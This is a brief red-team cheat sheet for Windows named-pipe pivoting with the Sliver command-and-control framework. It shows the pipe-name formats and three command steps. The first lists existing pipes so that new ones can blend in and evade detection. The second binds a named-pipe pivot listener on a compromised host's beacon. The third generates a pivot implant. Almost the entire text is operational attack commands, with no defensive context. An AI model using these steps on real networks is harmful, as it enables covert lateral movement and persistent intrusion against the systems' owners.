# Named Pipes

Pipe format:

- \\ServerName\pipe\PipeName

- \\.\pipe\PipeName

### 1) Enumerate named pipes on Windows systems to use their names to blend in

```
ls \\.\pipe\
```

### 2) Generate a pivot listener

```
[server] sliver (BEACON_NAME) > pivots named-pipe --bind PIPE_NAME
```

### 3) Generate a pivot implant

```
sliver > generate --named-pipe 127.0.0.1/pipe/PIPE_NAME -N OUR_PIPE_NAME --skip-symbols
```
